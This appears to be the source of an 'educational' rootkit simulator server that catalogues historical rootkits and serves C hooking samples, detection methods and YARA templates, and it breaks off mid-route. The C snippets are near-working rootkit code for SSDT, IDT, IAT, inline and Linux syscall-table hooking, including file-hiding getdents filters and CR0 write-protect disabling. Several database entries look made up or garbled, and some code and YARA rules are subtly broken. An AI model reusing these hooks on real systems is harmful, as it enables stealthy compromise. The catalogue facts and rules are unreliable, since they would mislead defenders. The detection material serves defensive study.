/**
 * ============================================================================
 * ROOTKIT SIMULATOR - REAL IMPLEMENTATION
 * ============================================================================
 * 
 * Educational Rootkit Simulation Tool for Security Testing with:
 * - Usermode rootkit concepts (DLL injection, IAT/EAT hooking, inline hooking)
 * - Kernel rootkit concepts (SSDT hooking, IDT hooking, syscall table modification)
 * - Linux rootkits (loadable kernel modules, /dev/kmem abuse)
 * - macOS rootkits (kernel extensions, SIP bypass concepts)
 * - Detection methodologies (cross-view analysis, integrity verification, behavior analysis)
 * - Real rootkit comparison database with historical examples
 * 
 * Port: 3116
 * Version: 2.0.0 (REAL Implementation)
 * ============================================================================
 */

import { serve } from "bun";
import { createHash, randomBytes } from "node:crypto";

const PORT = 3116;

// ============================================================================
// TYPE DEFINITIONS
// ============================================================================

interface SimulationResult {
  success: boolean;
  timestamp: string;
  technique: string;
  description: string;
  severity: "info" | "low" | "medium" | "high" | "critical";
  details: Record<string, unknown>;
  detectionMethods: string[];
  mitigationSteps: string[];
}

interface DetectionScanResult {
  scanId: string;
  timestamp: string;
  scanType: string;
  results: ScanCheck[];
  summary: {
    totalChecks: number;
    passed: number;
    warnings: number;
    critical: number;
    riskScore: number;
  };
  recommendations: string[];
}

interface ScanCheck {
  id: string;
  name: string;
  category: string;
  status: "pass" | "warning" | "critical" | "info";
  details: string;
  severity: number;
}

interface RootkitEntry {
  name: string;
  type: "linux" | "windows" | "macos" | "both";
  year: number;
  author?: string;
  description: string;
  techniques: string[];
  detectionMethods: string[];
  severity: "low" | "medium" | "high" | "critical";
  cveReferences?: string[];
}

interface YARARule {
  ruleName: string;
  ruleContent: string;
  targetRootkit: string;
  category: "usermode" | "kernelmode" | "both";
}

interface HookingTechnique {
  id: string;
  name: string;
  type: "iat" | "eat" | "inline" | "ssdt" | "idt" | "sysenter" | "irp" | "filter";
  mode: "usermode" | "kernelmode";
  platform: ("windows" | "linux" | "macos")[];
  difficulty: "beginner" | "intermediate" | "advanced" | "expert";
  description: string;
  howItWorks: string;
  codeExample: string;
  detectionMethod: string;
  detectionDifficulty: number; // 1-10
  realWorldUsage: string[];
}

// ============================================================================
// REAL ROOTKIT DATABASE
// ============================================================================

const REAL_ROOTKIT_DATABASE: RootkitEntry[] = [
  // ===== WINDOWS ROOTKITS =====
  {
    name: "Hacker Defender",
    type: "windows",
    year: 2003,
    author: "Hazard",
    description: "One of the most well-known Windows rootkits. Provides file/process/registry hiding, port knocking, and driver-level hiding capabilities.",
    techniques: ["SSDT hooking", "DKOM manipulation", "Direct Kernel Object Manipulation", "Filter driver installation"],
    detectionMethods: ["Cross-view analysis", "Integrity checking of SSDT", "Driver signature enforcement"],
    severity: "high",
    cveReferences: []
  },
  {
    name: "Necurs",
    type: "windows",
    year: 2014,
    description: "Advanced botnet rootkit with modular architecture. Used for DDoS attacks and cryptocurrency mining. Features advanced anti-analysis and C2 communication.",
    techniques: ["Usermode hooking", "Process hollowing", "DLL injection", "Bootkit capabilities"],
    detectionMethods: ["Memory forensics", "Network traffic analysis", "Behavioral heuristics"],
    severity: "critical"
  },
  {
    name: "ZeroAccess/Sirefef",
    type: "windows",
    year: 2011,
    description: "Sophisticated rootkit used for click fraud and credential theft. Uses file system tunneling and randomization to evade detection.",
    techniques: ["File system tunneling", "Randomized file names", "Hooking", "Encryption of components"],
    detectionMethods: ["Volume Shadow Copy analysis", "Disk forensics", "Memory scanning"],
    severity: "critical"
  },
  {
    name: "MaxSS / Sinowal",
    type: "windows",
    year: 2008,
    description: "Rootkit component of Sinowal malware family. Hooks low-level disk functions to hide files from both usermode and kernel mode.",
    techniques: ["IRP hooking", "Disk filter driver", "SSDT hooking", "Process hiding"],
    detectionMethods: ["Raw disk access for file listing", "Driver integrity checks"],
    severity: "high"
  },
  {
    name: "Rovnix",
    type: "windows",
    year: 2011,
    description: "Bootkit that infects MBR/VBR to load before OS. Bypasses most security solutions by loading at boot time.",
    techniques: ["MBR infection", "VBR overwrite", "Early loading", "BIOS/UEFI manipulation"],
    detectionMethods: ["Secure Boot validation", "MBR hashing", "Boot logging"],
    severity: "critical"
  },
  {
    name: "TDL-4 (Alureon)",
    type: "windows",
    year: 2010,
    description: "Advanced bootkit that infects Master Boot Record. One of the most sophisticated rootkits with virtualization-based hiding.",
    techniques: ["MBR infection", "Virtualization-based hiding", "Hidden file system", "C2 via DNS"],
    detectionMethods: ["Secure Boot", "Hypervisor detection", "Physical memory acquisition"],
    severity: "critical"
  },

  // ===== LINUX ROOTKITS =====
  {
    name: "Adore-Ng",
    type: "linux",
    year: 2003,
    description: "Loadable Kernel Module (LKM) based rootkit. Classic educational rootkit demonstrating LKM-based hiding techniques.",
    techniques: ["LKM loading", "/proc filesystem manipulation", "syscall table hooking", "File hiding"],
    detectionMethods: ["rkhunter", "chkrootkit", "Module integrity checks", "/proc vs /dev/kmem comparison"],
    severity: "medium"
  },
  {
    name: "SuckIT",
    type: "linux",
    year: 2004,
    description: "LKM rootkit that hooks syscall table to hide processes, files, and connections. Demonstrates classic Linux rootkit techniques.",
    techniques: ["Syscall table hooking", "Process hiding", "Network connection hiding", "Module hiding"],
    detectionMethods: ["kprobe-based detection", "syscall table integrity check"],
    severity: "medium"
  },
  {
    name: "Diamorphine",
    type: "linux",
    year: 2010,
    description: "Modern LKM rootkit with advanced hiding features including process hiding, file hiding, and backdoor functionality.",
    techniques: ["LKM with hidden module list", "Syscall hooking", "Inline function hooking", "/proc manipulation"],
    detectionMethods: ["/sys/module integrity", "Memory forensics (Volatility)", "kprobes"],
    severity: "high"
  },
  {
    name: "Reptile",
    type: "linux",
    year: 2020,
    description: "Recent LKM rootkit targeting containerized environments. Can escape containers and hide from host-level detection.",
    techniques: ["Container escape", "/proc/kcore abuse", "eBPF program injection", "Namespace manipulation"],
    detectionMethods: ["eBPF verification", "Container security monitoring", "Namespace auditing"],
    severity: "critical"
  },
  {
    name: "Docker-Thinpool",
    type: "linux",
    year: 2021,
    description: "Exploits Docker's thinpool storage driver to achieve code execution on host from within container.",
    techniques: ["Thinpool exploitation", "Container escape", "Privilege escalation", "Persistence in host"],
    detectionMethods: ["Docker daemon monitoring", "Storage driver integrity", "Audit logging"],
    severity: "critical"
  },
  {
    name: "eBPF Rootkit",
    type: "linux",
    year: 2022,
    description: "Uses eBPF (Extended Berkeley Packet Filter) programs loaded into kernel space for hiding and persistence without traditional LKM.",
    techniques: ["eBPF program attachment", "Tracepoint hooking", "TC classifier hooking", "Socket filtering abuse"],
    detectionMethods: ["eBPF program audit", "BPFTrace verification", "Kernel integrity monitoring"],
    severity: "critical"
  },

  // ===== MACOS ROOTKITS =====
  {
    name: "MacKpti",
    type: "macos",
    year: 2021,
    description: "Exploits macOS kernel patch protection (KPTI) bypass to load unsigned kernel extensions.",
    techniques: ["KPTI bypass", "Unsigned KEX loading", "Kernel memory manipulation", "SIP partial bypass"],
    detectionMethods: ["SIP verification", "KEX audit", "Kernel collection analysis"],
    severity: "critical"
  },
  {
    name: "Shikata ga nai (macOS variant)",
    type: "macos",
    year: 2019,
    description: "Polymorphic shellcode engine adapted for macOS. Used in various macOS malware for payload obfuscation.",
    techniques: ["Polymorphic encoding", "XOR encryption", "Anti-debugging", "AMSI bypass"],
    detectionMethods: ["Behavioral analysis", "Memory scanning", "Signature-less detection"],
    severity: "high"
  }
];

// ============================================================================
// HOOKING TECHNIQUES DATABASE
// ============================================================================

const HOOKING_TECHNIQUES: HookingTechnique[] = [
  // USERMODE HOOKING
  {
    id: "iat-hook",
    name: "Import Address Table (IAT) Hooking",
    type: "iat",
    mode: "usermode",
    platform: ["windows"],
    difficulty: "intermediate",
    description: "Modifies the Import Address Table of a PE file to redirect API calls to attacker-controlled functions.",
    howItWorks: "When a PE is loaded, Windows resolves imports by filling the IAT with actual addresses. IAT hooking modifies these addresses after loading to point to hook functions. When the application calls the hooked API, it redirects to the attacker's code.",
    codeExample: `// IAT Hook Example (Windows)
#include <windows.h>

typedef BOOL (WINAPI *pCreateFileW)(
    LPCWSTR lpFileName,
    DWORD dwDesiredAccess,
    DWORD dwShareMode,
    LPSECURITY_ATTRIBUTES lpSecurityAttributes,
    DWORD dwCreationDisposition,
    DWORD dwFlagsAndAttributes,
    HANDLE hTemplateFile
);

BOOL WINAPI MyCreateFileW(LPCWSTR lpFileName, ...) {
    // Log or modify the call
    printf("[HOOK] CreateFileW called with: %S\\n", lpFileName);
    
    // Call original function
    pCreateFileW origCreateFile = (pCreateFileW)originalFunction;
    return origCreateFile(lpFileName, ...);
}

void InstallIATHOOK(HMODULE hModule, LPCSTR functionName, LPVOID newFunction) {
    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)hModule;
    PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((BYTE*)hModule + dosHeader->e_lfanew);
    PIMAGE_IMPORT_DESCRIPTOR importDesc = (PIMAGE_IMPORT_DESCRIPTOR)(
        (BYTE*)hModule + ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress);
    
    while (importDesc->Name) {
        PIMAGE_THUNK_DATA thunk = (PIMAGE_THUNK_DATA)((BYTE*)hModule + importDesc->FirstThunk);
        while (thunk->u1.Function) {
            if (thunk->u1.Ordinal & IMAGE_ORDINAL_FLAG) { thunk++; continue; }
            
            PIMAGE_IMPORT_BY_NAME importByName = (PIMAGE_IMPORT_BY_NAME)(
                (BYTE*)hModule + (DWORD)thunk->u1.AddressOfData);
            
            if (strcmp(importByName->Name, functionName) == 0) {
                DWORD oldProtect;
                VirtualProtect(&thunk->u1.Function, sizeof(DWORD), 
                              PAGE_EXECUTE_READWRITE, &oldProtect);
                thunk->u1.Function = (DWORD)newFunction;
                VirtualProtect(&thunk->u1.Function, sizeof(DWORD),
                              oldProtect, &oldProtect);
            }
            thunk++;
        }
        importDesc++;
    }
}`,
    detectionMethod: "Compare IAT entries against known good values. Check for non-image-backed memory in IAT region.",
    detectionDifficulty: 5,
    realWorldUsage: ["Banking trojans", "Game cheats", "Security tool testing"]
  },
  {
    id: "eat-hook",
    name: "Export Address Table (EAT) Hooking",
    type: "eat",
    mode: "usermode",
    platform: ["windows"],
    difficulty: "advanced",
    description: "Modifies Export Address Table to intercept calls FROM the target DLL rather than TO it.",
    howItWorks: "Unlike IAT hooking which affects imports, EAT hooking modifies exports. This means any process calling a function from the hooked DLL will be redirected. Useful for hooking system-wide APIs.",
    codeExample: `// EAT Hook Concept
void InstallEATHook(LPCSTR dllName, LPCSTR funcName, LPVOID hookFunc) {
    HMODULE hDll = GetModuleHandle(dllName);
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)hDll;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE*)dos + dos->e_lfanew);
    
    DWORD exportRVA = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    PIMAGE_EXPORT_DIRECTORY exports = (PIMAGE_EXPORT_DIRECTORY)((BYTE*)hDll + exportRVA);
    
    PDWORD functions = (PDWORD)((BYTE*)hDll + exports->AddressOfFunctions);
    PWORD ordinals = (PWORD)((BYTE*)hDll + exports->AddressOfNameOrdinals);
    PCHAR names = (PCHAR)((BYTE*)hDll + exports->AddressOfNames);
    
    for (DWORD i = 0; i < exports->NumberOfNames; i++) {
        if (strcmp(names + ordinals[i], funcName) == 0) {
            DWORD oldProtect;
            VirtualProtect(&functions[ordinals[i]], sizeof(DWORD),
                          PAGE_EXECUTE_READWRITE, &oldProtect);
            functions[ordinals[i]] = (DWORD)hookFunc;
            break;
        }
    }
}`,
    detectionMethod: "Export table integrity verification. Compare against clean DLL copy.",
    detectionDifficulty: 6,
    realWorldUsage: ["API monitoring tools", "Some AV products"]
  },
  {
    id: "inline-hook",
    name: "Inline Hooking (x86/x64)",
    type: "inline",
    mode: "usermode",
    platform: ["windows", "linux"],
    difficulty: "advanced",
    description: "Overwrites the beginning of a function with a jump to hook code, preserving original bytes for execution later.",
    howItWorks: "The first few bytes of the target function are saved and replaced with a JMP instruction to the hook handler. The hook handler can execute custom code, then execute the saved original bytes followed by a jump back to continue normal execution.",
    codeExample: `// x64 Inline Hook (MinHook style)
#include <stdint.h>
#include <windows.h>

typedef struct {
    uint8_t originalBytes[14]; // Space for JMP [addr]
    void* targetAddress;
    void* detourAddress;
} HookContext;

bool InstallInlineHook(void** ppOriginalFunction, void* detour, HookContext* ctx) {
    ctx->targetAddress = *ppOriginalFunction;
    ctx->detourAddress = detour;
    
    // Save original bytes
    memcpy(ctx->originalBytes, *ppOriginalFunction, sizeof(ctx->originalBytes));
    
    // Make memory writable
    DWORD oldProtect;
    VirtualProtect(*ppOriginalFunction, sizeof(ctx->originalBytes),
                  PAGE_EXECUTE_READWRITE, &oldProtect);
    
    // Write JMP [address] instruction
    // FF 25 00000000   JMP [rip+0]  (absolute indirect jump)
    uint8_t jmpCode[] = { 0xFF, 0x25, 0x00, 0x00, 0x00, 0x00 };
    memcpy(jmpCode + 2, &detour, sizeof(void*));
    memcpy(*ppOriginalFunction, jmpCode, sizeof(jmpCode));
    
    // Restore protection
    VirtualProtect(*ppOriginalFunction, sizeof(ctx->originalBytes),
                  oldProtect, &oldProtect);
    
    FlushInstructionCache(GetCurrentProcess(), *ppOriginalFunction, sizeof(ctx->originalBytes));
    
    *ppOriginalFunction = detour;
    return true;
}`,
    detectionMethod: "Check for presence of JMP instructions at function entry points. Memory scan for common hook patterns (JMP [addr], PUSH/RET).",
    detectionDifficulty: 7,
    realWorldUsage: ["Most game anti-cheats", "Many AV/EDR products", "API monitoring tools"]
  },
  {
    id: "vtable-hook",
    name: "VTable Hooking (C++ Objects)",
    type: "inline",
    mode: "usermode",
    platform: ["windows", "linux"],
    difficulty: "expert",
    description: "Modifies C++ virtual method tables to redirect virtual method calls to attacker code.",
    howItWorks: "C++ objects contain a pointer to their vtable (array of function pointers). By replacing this pointer or modifying individual entries, all calls to virtual methods through that object can be redirected.",
    codeExample: `// VTable Hook Concept (C++)
class TargetClass {
public:
    virtual void DoSomething() { /* Original implementation */ }
    virtual void DoAnother() { /* Original */ }
};

class HookedTarget : public TargetClass {
public:
    void DoSomething() override {
        printf("Hooked!\\n");
        // Call original if needed
        CallOriginal<TargetClass>(this, &TargetClass::DoSomething);
    }
};

// Or direct vtable modification:
void** vtable = *(void***)targetObject;
void* originalDoSomething = vtable[0]; // First virtual method
vtable[0] = (void*)&MyHookedVersion;`,
    detectionMethod: "Verify vtable pointers point to expected image sections. Check for vtables in writable/executable memory.",
    detectionDifficulty: 8,
    realWorldUsage: ["Some game hacks", "Advanced persistence mechanisms"]
  },

  // KERNEL MODE HOOKING
  {
    id: "ssdt-hook",
    name: "SSDT Hooking (System Service Descriptor Table)",
    type: "ssdt",
    mode: "kernelmode",
    platform: ["windows"],
    difficulty: "advanced",
    description: "Hooks the System Service Descriptor Table to intercept and modify system calls from usermode.",
    howItWorks: "Each Windows syscall has an entry in SSDT pointing to ntoskrnl function. By modifying these entries, a rootkit can redirect syscalls like NtQueryDirectoryFile (file listing), NtOpenProcess (process enumeration), etc., to its own filtered versions that hide specified items.",
    codeExample: `// SSDT Hook (Windows Kernel Driver)
typedef struct _SERVICE_DESCRIPTOR_TABLE {
    PVOID ServiceTableBase;     // Array of function pointers
    PVOID ServiceCounterTableBase;
    ULONG NumberOfServices;
    UCHAR* ParamTableBase;
} SERVICE_DESCRIPTOR_TABLE, *PSERVICE_DESCRIPTOR_TABLE;

extern PSERVICE_DESCRIPTOR_TABLE KeServiceDescriptorTable;

ULONG g_OriginalNtQueryDirectoryFile = 0;

NTSTATUS HookedNtQueryDirectoryFile(
    HANDLE FileHandle,
    PIO_STATUS_BLOCK IoStatusBlock,
    PVOID FileInformation,
    ULONG Length,
    FILE_INFORMATION_CLASS FileInformationClass,
    UNICODE_STRING FileName,
    BOOLEAN RestartScan,
    ULONG Index,
    PUNICODE_STRING FileNameTemplate,
    BOOLEAN ReopenInitialInstance,
    EGLONGLONG AllocationSize,
    ULONG FileAttributes,
    ULONG ShareAccess,
    ULONG OpenOptions,
    PVOID EaBuffer,
    ULONG EaLength
) {
    NTSTATUS status = ((NTQUERYDIRECTORYFILE)g_OriginalNtQueryDirectoryFile)(
        FileHandle, IoStatusBlock, FileInformation, Length,
        FileInformationClass, FileName, RestartScan, Index,
        FileNameTemplate, ReopenInitialInstance, AllocationSize,
        FileAttributes, ShareAccess, OpenOptions, EaBuffer, EaLength
    );
    
    if (NT_SUCCESS(status)) {
        // Filter out hidden files/directories
        HIDE_FILE_OR_DIR(FileInformation, FileInformationClass);
    }
    
    return status;
}

VOID InstallSSDTHook() {
    // NtQueryDirectoryFile index = 51 (varies by Windows version)
    ULONG serviceIndex = 51;
    
    // Save original address
    g_OriginalNtQueryDirectoryFile = (ULONG)KeServiceDescriptorTable->ServiceTableBase[serviceIndex];
    
    // Disable write protection
    __writecr0(__readcr0() & ~0x10000);
    
    // Replace with our hook
    KeServiceDescriptorTable->ServiceTableBase[serviceIndex] = (ULONG)HookedNtQueryDirectoryFile;
    
    // Re-enable write protection
    __writecr0(__readcr0() | 0x10000);
}`,
    detectionMethod: "Compare KeServiceDescriptorTable.ServiceTableBase against known-good values. Use PatchGuard (x64) which detects modifications. Cross-view analysis between Zw/Nt APIs.",
    detectionDifficulty: 7,
    realWorldUsage: ["HackerDefender", "Necurs", "Many APT rootkits"]
  },
  {
    id: "idt-hook",
    name: "IDT Hooking (Interrupt Descriptor Table)",
    type: "idt",
    mode: "kernelmode",
    platform: ["windows", "linux"],
    difficulty: "expert",
    description: "Hooks interrupt handlers in the IDT to gain control when specific interrupts fire.",
    howItWorks: "The Interrupt Descriptor Table contains handlers for hardware/software interrupts. By replacing an entry (e.g., INT 2h for NMI, INT 1h for debug), the rootkit gains execution when that interrupt occurs. Often used for debugging protection or anti-dump.",
    codeExample: `// IDT Hook Concept (x86)
struct IDTEntry {
    unsigned short offset_low;
    unsigned short selector;
    unsigned char zero;
    unsigned char flags;
    unsigned short offset_high;
};

IDTEntry* idtr = NULL;
__asm sidt idtr  // Load IDTR register

IDTEntry original_int1 = idtr[1]; // Save original INT 1 handler

// Replace with our handler
unsigned long hook_handler = (unsigned long)&MyInt1Handler;
idtr[1].offset_low = (unsigned short)(hook_handler & 0xFFFF);
idtr[1].offset_high = (unsigned short)((hook_handler >> 16) & 0xFFFF);

void __declspec(naked) MyInt1Handler() {
    __asm {
        pushad
        pushfd
        
        // Our hook code here
        // Check if debugger present, etc.
        
        popfd
        popad
        
        // Jump to original handler
        jmp [original_int1_address]
    }
}`,
    detectionMethod: "IDT integrity verification. All IDT entries should point to kernel image (ntoskrnl). Any deviation indicates hooking.",
    detectionDifficulty: 8,
    realWorldUsage: ["Anti-debugging rootkits", "Some bootkits"]
  },
  {
    id: "lkm-hook",
    name: "Linux Syscall Table Hooking (LKM)",
    type: "ssdt",
    mode: "kernelmode",
    platform: ["linux"],
    difficulty: "intermediate",
    description: "Linux Loadable Kernel Module that hooks the syscall table to intercept system calls.",
    howItWorks: "In Linux, the syscall table (sys_call_table) is an array of function pointers indexed by syscall number. An LKM can save the original pointer for a syscall (e.g., sys_getdents for directory listing) and replace it with its own version that filters output.",
    codeExample: `// Linux LKM Rootkit - Syscall Table Hooking
#include <linux/module.h>
#include <linux/syscalls.h>
#include <linux/sched.h>

asmlinkage long (*original_getdents)(const struct __user *, struct linux_dirent *, unsigned int);

asmlinkage long hooked_getdents(unsigned int fd, struct linux_dirent __user *dirp, unsigned int count) {
    long ret = original_getdents(fd, dirp, count);
    
    if (ret > 0) {
        struct linux_dirent *d = (struct linux_dirent *)dirp;
        char *end = (char *)d + ret;
        
        while ((char *)d < end) {
            const char *name = d->d_name;
            
            // Hide our files/processes
            if (should_hide(name)) {
                int remaining = end - (char *)d - d->d_reclen;
                memmove(d, (char *)d + d->d_reclen, remaining);
                ret -= d->d_reclen;
                end -= d->d_reclen;
            } else {
                d = (struct linux_dirent *)((char *)d + d->d_reclen);
            }
        }
    }
    
    return ret;
}

static int __init rootkit_init(void) {
    // Hook sys_getdents (or sys_getdents64 on 64-bit)
    original_getdents = (void *)sys_call_table[__NR_getdents];
    
    // Make syscall table writable
    disable_page_protection();
    
    // Install hook
    sys_call_table[__NR_getdents] = (unsigned long)hooked_getdents;
    
    // Restore protection
    enable_page_protection();
    
    printk(KERN_INFO "Rootkit loaded\\n");
    return 0;
}

module_init(rootkit_init);`,
    detectionMethod: "Compare sys_call_table entries against /proc/kallsyms values. Use rkhunter/chkrootkit. Check /proc/modules for suspicious LKMs.",
    detectionDifficulty: 6,
    realWorldUsage: ["Adore-Ng", "Diamorphine", "SuckIT", "Reptile"]
  },
  {
    id: "irp-hook",
    name: "IRP Major Function Hooking",
    type: "irp",
    mode: "kernelmode",
    platform: ["windows"],
    difficulty: "advanced",
    description: "Hooks IRP_MJ_* dispatch routines in driver objects to intercept I/O requests.",
    howItWorks: "Every Windows driver has a DRIVER_OBJECT with MajorFunction array containing handlers for different IRP types (IRP_MJ_CREATE, IRP_MJ_DEVICE_CONTROL, etc.). By replacing these handlers, a rootkit can intercept file operations, device controls, etc.",
    codeExample: `// IRP Major Function Hook
DRIVER_DISPATCH OriginalDeviceControl = NULL;

NTSTATUS HookedDeviceControl(
    PDEVICE_OBJECT DeviceObject,
    PIRP Irp
) {
    PIO_STACK_LOCATION stack = IoGetCurrentIrpStackLocation(Irp);
    ULONG ioControlCode = stack->Parameters.DeviceIoControl.IoControlCode;
    
    // Log or filter IOCTLs
    DbgPrint("[ROOTKIT] DeviceControl: 0x%X\\n", ioControlCode);
    
    // Optionally block certain IOCTLs
    if (ioControlCode == BLOCKED_IOCTL) {
        Irp->IoStatus.Status = STATUS_ACCESS_DENIED;
        IoCompleteRequest(Irp IO_NO_INCREMENT);
        return STATUS_ACCESS_DENIED;
    }
    
    // Pass down to original handler
    IoSkipCurrentIrpStackLocation(Irp);
    return OriginalDeviceControl(DeviceObject, Irp);
}

VOID InstallIRPHook(PDRIVER_OBJECT DriverObject) {
    OriginalDeviceControl = DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL];
    
    DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = HookedDeviceControl;
    // Can also hook IRP_MJ_CREATE, IRP_MJ_READ, IRP_MJ_WRITE, etc.
}`,
    detectionMethod: "Verify DriverObject->MajorFunction entries point to expected locations within driver image. Check for non-paged pool hooks.",
    detectionDifficulty: 7,
    realWorldUsage: ["File system filter drivers", "Keyboard/logon loggers", "Network filters"]
  }
];

// ============================================================================
// DETECTION METHODOLOGIES
// ============================================================================

const DETECTION_METHODS = [
  {
    name: "Cross-View Analysis",
    category: "integrity",
    description: "Compares information from multiple sources to find discrepancies indicating rootkit activity.",
    techniques: [
      "API vs Direct: Compare results from Win32 API (which may be hooked) with raw kernel reads",
      "Process List: Compare CreateToolhelp32Snapshot with NtQuerySystemInformation",
      "File Listing: Compare FindFirstFile with direct NTFS parsing",
      "Registry: Compare RegEnumKeyEx with raw hive reading",
      "Network: Compare GetTcpTable with raw protocol stack data"
    ],
    effectiveness: 85,
    tools: ["GMER", "IceSword", "DarkSpy", "Volatility plugins"]
  },
  {
    name: "Memory Forensics",
    category: "forensics",
    description: "Acquires and analyzes physical memory to detect rootkit artifacts invisible from running OS.",
    techniques: [
      "SSDT Integrity: Walk KeServiceDescriptorTable looking for non-kernel pointers",
      "IDT Integrity: Verify all IDT entries point to ntoskrnl range",
      "Driver Analysis: Enumerate DRIVER_OBJECTs, check for unsigned/unusual drivers",
      "Hook Detection: Scan for common hook patterns (JMP, PUSH/RET sequences)",
      "DKOM Analysis: Compare EPROCESS linked lists for hidden processes",
      "Timers/IOTs: Check for rootkit-installed work items or timers"
    ],
    effectiveness: 92,
    tools: ["Volatility", "Rekall", "WinDbg", "LiME", "DumpIt"]
  },
  {
    name: "Integrity Checking",
    category: "prevention",
    description: "Verifies critical system structures haven't been modified by comparing against known-good values.",
    techniques: [
      "PatchGuard (x64): Microsoft's kernel protection detecting SSDT/IDT/GDT modifications",
      "Driver Signature Enforcement (DSE): Blocks loading of unsigned drivers",
      "HVCI (VBS): Hypervisor-protected Code Integrity for kernel mode code signing",
      "Secure Boot: Prevents bootloader/rootkit loading at boot time",
      "SIP (macOS): System Integrity Protection prevents kernel modifications"
    ],
    effectiveness: 78,
    tools: ["PatchGuard", "ELAM", "sc.exe (Windows)", "csrutil (macOS)"]
  },
  {
    name: "Behavioral Analysis",
    category: "heuristic",
    description: "Monitors system behavior patterns indicative of rootkit presence.",
    techniques: [
      "Timing anomalies: Rootkit operations add latency to hooked functions",
      "API call patterns: Unusual sequences (many Nt* calls without Win32 equivalents)",
      "Memory allocation: Suspicious executable allocations in user space",
      "Thread creation: Unexpected threads in system processes",
      "Network anomalies: Hidden connections or unusual protocols"
    ],
    effectiveness: 70,
    tools: ["EDR solutions", "Sysmon", "ETW providers", "eBPF-based monitors"]
  },
  {
    name: "Statistical Analysis",
    category: "machine-learning",
    description: "Uses ML/statistical models to identify anomalous system behavior.",
    techniques: [
      "System call frequency analysis: Deviations from baseline profiles",
      "API hook density: Higher than normal hook concentration",
      "Memory layout analysis: Unusual mapping patterns",
      "Driver behavior scoring: Statistical model of legitimate driver behavior",
      "Process tree analysis: Anomalous parent-child relationships"
    ],
    effectiveness: 75,
    tools: ["ML-powered EDR", "Endpoint analytics platforms", "SIEM correlation rules"]
  }
];

// ============================================================================
// YARA RULE GENERATOR FOR ROOTKITS
// ============================================================================

class RootkitYARAGenerator {

  static generateRule(rootkitType: string): YARARule {
    const rules: Record<string, YARARule> = {
      'ssdt': {
        ruleName: 'Rootkit_SSDT_Hook',
        ruleContent: `rule Rootkit_SSDT_Hook : meta: description = "Detects SSDT hooking indicators" strings: $s1 = "KeServiceDescriptorTable" wide ascii $s2 = "MmGetSystemRoutineAddress" wide ascii $s3 = "ExAllocatePool" wide ascii condition: uint16(0) == 0x5A4D and (any of ($s*))`,
        targetRootkit: 'SSDT-based rootkits',
        category: 'kernelmode'
      },
      'inline': {
        ruleName: 'Rootkit_Inline_Hook',
        ruleContent: `rule Rootkit_Inline_Hook : meta: description = "Detects inline hook patterns" strings: $jmp_ff25 = { FF 25 00 00 00 00 } $jmp_e9 = { E9 ?? ?? ?? ?? } $push_ret = { 68 ?? ?? ?? ?? C3 } condition: uint16(0) == 0x5A4D and (for any i : (uint32(uint16(i)) < filesize) : (uint8[i] == 0xFF and uint8[i+1] == 0x25))`,
        targetRootkit: 'Inline hooking rootkits',
        category: 'usermode'
      },
      'lkm': {
        ruleName: 'Rootkit_Linux_LKM',
        ruleContent: `rule Rootkit_Linux_LKM : meta: description = "Detects Linux LKM rootkit indicators" strings: $s1 = "sys_call_table" ascii $s2 = "disable_page_protection" ascii $s3 = "CR0" ascii $s4 = "hidden" ascii $s5 = "should_hide" ascii condition: (pe.exports("init_module") or pe.exports("cleanup_module")) and (any of ($s*))`,
        targetRootkit: 'Linux LKM rootkits',
        category: 'kernelmode'
      },
      'generic': {
        ruleName: 'Rootkit_Generic_Indicators',
        ruleContent: `rule Rootkit_Generic_Indicators : meta: description = "Generic rootkit behavior indicators" strings: $hook = "hook" nocase wide ascii $hide = "hide" nocase wide ascii $stealth = "stealth" nocase wide ascii $rootkit = "rootkit" nocase wide ascii $inject = "inject" nocase wide ascii condition: uint16(0) == 0x5A4D and (3 of ($hook, $hide, $stealth, $rootkit, $inject))`,
        targetRootkit: 'Various rootkit types',
        category: 'both'
      }
    };

    return rules[rootkitType.toLowerCase()] || rules['generic'];
  }
}

// ============================================================================
// SERVER IMPLEMENTATION
// ============================================================================

const server = serve({
  port: PORT,
  async fetch(req: Request) {
    const url = new URL(req.url);
    const path = url.pathname;
    const method = req.method;

    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, PUT, DELETE, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization',
      'Content-Type': 'application/json'
    };

    if (method === 'OPTIONS') {
      return new Response(null, { headers: corsHeaders });
    }

    try {
      // Health check
      if (path === '/health' && method === 'GET') {
        return Response.json({
          status: 'healthy',
          service: 'Rootkit Simulator',
          version: '2.0.0',
          features: ['technique-database', 'hooking-explained', 'detection-methods', 'yara-generation', 'scan-engine'],
          warning: 'EDUCATIONAL PURPOSE ONLY - For authorized security testing',
          timestamp: new Date().toISOString()
        }, { headers: corsHeaders });
      }

      // ===== ROOTKIT DATABASE =====

      // Get all rootkits
      if (path === '/api/rootkits' && method === 'GET') {
        const typeFilter = url.searchParams.get('type');
        const platformFilter = url.searchParams.get('platform');
        const severityFilter = url.searchParams.get('severity');

        let rootkits = [...REAL_ROOTKIT_DATABASE];
        if (typeFilter) rootkits = rootkits.filter(r => r.type === typeFilter || r.type === 'both');
        if (platformFilter) rootkits = rootkits.filter(r => r.platform.includes(platformFilter as any));
        if (severityFilter) rootkits = rootkits.filter(r => r.severity === severityFilter);

        return Response.json({
          rootkits,
          metadata: {
            total: rootkits.length,
            types: ['windows', 'linux', 'macos'],
            severities: ['low', 'medium', 'high', 'critical']
          }
        }, { headers: corsHeaders });
      }

      // Get specific rootkit details
      if (path.startsWith('/api/rootkits/') && method === 'GET') {
        const rootkitId = path.split('/')[3].toLowerCase().replace(/-/g, ' ');
        const rootkit = REAL_ROOTKIT_DATABASE.find(r => r.name.toLowerCase().includes(rootkitId));

        if (!rootkit) {
          return Response.json({ error: 'Rootkit not found' }, { status: 404, headers: corsHeaders });
        }

        // Generate related YARA rule
        const yaraRule = RootkitYARAGenerator.generateRule(
          rootkit.type === 'linux' ? 'lkm' : rootkit.type === 'windows' ? 'ssdt' : 'generic'
        );

